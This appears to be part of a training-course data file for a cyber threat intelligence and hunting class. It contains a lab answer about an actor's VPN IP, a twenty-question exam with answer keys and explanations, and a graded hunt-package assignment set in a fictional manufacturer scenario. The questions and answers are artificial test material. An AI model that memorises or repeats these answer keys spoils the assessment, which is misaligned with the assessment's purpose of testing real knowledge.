          { q: 'From which external IP address did the actor\'s VPN sessions come?', accept: ['198.51.100.97'], hint: 'index=vpn sourcetype=kestrel:vpn user=<the task author> | stats count min(time_utc) max(time_utc) values(result) BY src_ip', explain: '198.51.100.97. smarsh\'s normal home address is 198.51.100.37. The actor\'s sessions (23 February, 25 February, 2 March) all started between about 22:30 and 03:30 CST, after two denied MFA pushes on 22 February, and line up with the task registrations and with the 2 March upload of about 19.8 GB from KST-FS-01 to upload.coldvault.test by dsupd.exe, a renamed rclone (T1567.002).' }
        ]
      },
      check: { title: 'Week 9 exam', questions: [
        { q: 'An intel analyst rates each report\'s source, compares it with other reporting, and writes an assessment of how likely Kestrel is to be targeted. Which phase of the intelligence life cycle is this?', options: ['Collection', 'Processing', 'Analysis', 'Dissemination'], answer: 2, explain: 'Judging reliability, connecting information and drawing a conclusion with a confidence level is analysis.' },
        { q: 'Which product is an example of tactical intelligence in the four-level model?', options: ['A list of C2 IP addresses for the firewall', 'A description of how an actor uses scheduled tasks and rundll32, mapped to ATT&CK', 'A board briefing on sector-wide espionage trends and their likely cost to the business', 'A notice that a campaign against VPN appliances started in January'], answer: 1, explain: 'TTPs mapped to ATT&CK are tactical. The IP list is technical, the board briefing is strategic, and the campaign notice is operational.' },
        { q: 'A peer at another manufacturer shares a report and says it may be shared inside Kestrel only, not with Kestrel\'s partners or clients. Which TLP label matches?', options: ['TLP:GREEN', 'TLP:AMBER, with a note asking recipients not to tell clients', 'TLP:AMBER+STRICT', 'TLP:CLEAR'], answer: 2, explain: 'AMBER+STRICT restricts sharing to the recipient\'s own organization. AMBER would also allow clients, and a note added to the report does not change what the label permits.' },
        { q: 'A vendor with a long record of accurate reporting publishes a claim that no one else has confirmed but that is logical and consistent with what is known about the actor. Which Admiralty rating fits BEST?', options: ['A1', 'E5', 'F6', 'B2'], answer: 3, explain: 'A mostly accurate history is B (usually reliable); unconfirmed but logical and consistent information is 2 (probably true). A1 would need complete reliability and independent confirmation.' },
        { q: 'An insider copies CAD files to a personal cloud account the week before leaving for a competitor. What is the MOST likely motivation?', options: ['Ideology', 'Financial or competitive gain', 'Espionage on behalf of a foreign government', 'Notoriety'], answer: 1, explain: 'An employee taking designs to a new employer is most likely after personal or competitive gain. Nothing in the scenario points to a government sponsor or to ideology.' },
        { q: 'Which indicator type sits at the top of the Pyramid of Pain?', options: ['Domain names', 'Tools', 'Network/host artifacts', 'TTPs'], answer: 3, explain: 'TTPs are at the top because changing them forces the attacker to change how they operate.' },
        { q: 'Which STIX 2.1 object would hold the detection pattern [ipv4-addr:value = \'203.0.113.63\'] with a validity period?', options: ['indicator', 'observed-data', 'infrastructure', 'sighting'], answer: 0, explain: 'An indicator holds a pattern, pattern_type and valid_from (and optionally valid_until). observed-data records what was seen; it does not define a detection.' },
        { q: 'What is the role of TAXII relative to STIX?', options: ['TAXII is the newer version of STIX that replaces its JSON objects with a compact binary format', 'TAXII defines how STIX content is exchanged over HTTPS through API roots and collections', 'TAXII is a sharing label, like TLP, that travels with a STIX bundle and limits who may read it','TAXII converts Sigma rules and STIX patterns into SIEM queries'], answer: 1, explain: 'STIX is the format; TAXII is the transport protocol for exchanging it.' },
        { q: 'In MISP, an analyst adds the email subject line used by a phishing campaign to an event. How should to_ids be set?', options: ['ON, because it came from a trusted advisory and subjects are specific', 'OFF, because subjects are generic context that would match legitimate mail', 'ON, but only for 24 hours, because subjects change with each wave', 'It does not matter; to_ids only affects how the event is displayed'], answer: 1, explain: 'Subjects are easy to change and often match ordinary mail. Keep them as context with to_ids OFF. to_ids controls which attributes go to detection exports.' },
        { q: 'Kestrel\'s MISP is connected to an ISAC community. An event contains TLP:AMBER content. Which distribution setting prevents it from synchronizing to other members?', options: ['All communities', 'Connected communities', 'This community only', 'Your organisation only'], answer: 3, explain: 'Your organisation only keeps the event on Kestrel\'s instance. The other settings allow synchronization to some or all connected organizations.' },
        { q: 'An analyst finds that an IP in a MISP event matched 900 benign proxy rows because it belongs to a shared hosting provider. What should the analyst record against that attribute?', options: ['A false-positive sighting (type 1) and set to_ids OFF', 'A sighting of type 0 so other analysts see it was matched', 'A new galaxy cluster for the hosting provider behind it', 'Nothing on the attribute; delete the event and re-import it'], answer: 0, explain: 'A false-positive sighting tells other analysts the attribute is noisy, and turning off to_ids stops it reaching detection tools.' },
        { q: 'A machine-learning model flags a server for unusual outbound data volume compared with its peers, and an analyst investigates. Which hunt type is this?', options: ['Intel-driven', 'Hypothesis-driven', 'Analytics-driven', 'Compliance-driven'], answer: 2, explain: 'A statistical or machine-learning lead starts an analytics-driven hunt.' },
        { q: 'In the hunting loop, what happens in the "inform and enrich" step?', options: ['A hypothesis is written from intelligence or ATT&CK', 'Data is searched with stacking and pivots across sources', 'Findings are turned into detections, baselines and better data collection', 'The incident is contained and the affected hosts are cleaned'], answer: 2, explain: 'The final step feeds what the hunt learned back into automated detection and visibility, so the next loop starts stronger.' },
        { q: 'An analyst stacks scheduled tasks across 500 hosts. Which result deserves investigation FIRST?', options: ['A Windows built-in task present on all 500 hosts, identical to the one in the gold image', 'A vendor update task on 480 hosts that was registered by the software installer last week', 'A task on one host that runs C:\\Users\\Public\\svchost.exe and was registered by a user account last week', 'A task on 3 hosts that matches an approved software exception and runs from Program Files'], answer: 2, explain: 'Rare across the fleet, a system binary name in a user-writable folder, and recently registered by a user: all classic signs of malicious persistence.' },
        { q: 'Sysmon event 10 shows rundll32.exe opening lsass.exe with GrantedAccess 0x1FFFFF and comsvcs.dll in the CallTrace. Which technique does this indicate?', options: ['T1053.005 Scheduled Task', 'T1003.001 OS Credential Dumping: LSASS Memory', 'T1567.002 Exfiltration to Cloud Storage', 'T1190 Exploit Public-Facing Application'], answer: 1, explain: 'Full access to LSASS from rundll32 calling comsvcs.dll is the MiniDump method of dumping LSASS memory: T1003.001.' },
        { q: 'Which access right in a GrantedAccess mask is the one that lets a process read LSASS memory?', options: ['PROCESS_QUERY_LIMITED_INFORMATION (0x1000)', 'PROCESS_TERMINATE (0x0001)', 'PROCESS_CREATE_THREAD (0x0002)', 'PROCESS_VM_READ (0x0010)'], answer: 3, explain: 'PROCESS_VM_READ (0x0010) allows reading a process\'s memory. Masks like 0x1010, 0x1410 and 0x1FFFFF include it; 0x1000 and 0x1400 do not.' },
        { q: 'An IOC sweep for an advisory\'s indicators finds nothing, but the advisory describes the actor\'s persistence and credential-dumping behavior in detail. What should the SOC do NEXT?', options: ['Close the advisory as not applicable', 'Block the indicators and wait for new ones', 'Hunt for the described behaviors in endpoint and network data', 'Ask the vendor for an updated hash list before doing anything else'], answer: 2, explain: 'Infrastructure rotates; behavior persists. A TTP-based hunt is the right next step after a clean IOC sweep.' },
        { q: 'A hunt confirms that an attacker dumped LSASS on an engineering workstation and created a persistence task on a file server. What should the hunter do FIRST?', options: ['Delete the scheduled tasks on both hosts right away so the attacker loses persistence', 'Continue hunting alone for another week to be certain of the scope', 'Email the affected users and ask them to change their passwords today','Escalate to incident response with the findings and preserve the evidence'], answer: 3, explain: 'Confirmed malicious activity becomes an incident. Escalate with evidence so IR can scope and contain in a coordinated way. Deleting tasks or tipping off users early can alert the attacker and destroy evidence.' },
        { q: 'Why does a hunt package include the exact queries, cut-offs and baselines used?', options: ['So the hunt can be repeated and checked by another analyst', 'Because Sigma requires every rule to cite its query', 'To make the report long enough for leadership', 'Because TLP rules require the method to be shared'], answer: 0, explain: 'Recording the method makes the hunt reproducible: someone else can rerun it later, verify the result, or extend it to new data.' },
        { q: 'A new Sigma rule built from a hunt fires on the real malicious event and on 40 events a day from an approved backup agent. What is the BEST way to tune it?', options: ['Remove the condition that matches the attacker\'s behavior and keep the rest of the rule', 'Add an exclusion for the backup agent by its exact full path and signer', 'Exclude every process whose file name ends in .exe from the selection', 'Lower the rule level to informational and leave it enabled'], answer: 1, explain: 'Precise allowlisting removes the known benign source without weakening the detection. Broad exclusions or deleting the core logic would blind the rule to the attacker.' }
      ] },
      submit: {
        prompt: 'Assemble your Hunt package for COPPER FOUNDRY at Kestrel, using the sections from today\'s lesson. Include: a bottom line up front for Dana Whitfield and the CISO (is the actor in Kestrel, where, since when, and what has been taken); the hypotheses you tested, with ATT&CK IDs; scope, data sources, time range and known gaps; your method (stacking fields, cut-offs, baselines, and the IOC sweep with its result); every finding with its evidence; a timeline in UTC and CST from the first failed VPN sign-in to the last upload; the compromised hosts and accounts; the new indicators for MISP with to_ids and TLP decisions; one detection rule (Sigma or a precise description) for a behavior you found, with how you would test it; and recommendations for incident response, IT and leadership, each with an owner.',
        minWords: 350,
        rubric: [
          'Bottom line answers the CISO\'s question with host, accounts, dates and data at risk',
          'Hypotheses, scope, data sources, gaps and method are specific enough to rerun the hunt',
          'Timeline is complete and correct, with UTC and CST and a source for each entry',
          'New indicators are listed with correct to_ids and TLP decisions, and the detection rule targets behavior and has a test plan',
          'Recommendations are prioritized, owned and include escalation to incident response and the adm_jsmith and smarsh credentials'
        ],
        portfolio: true
      }
    }
  ]
});
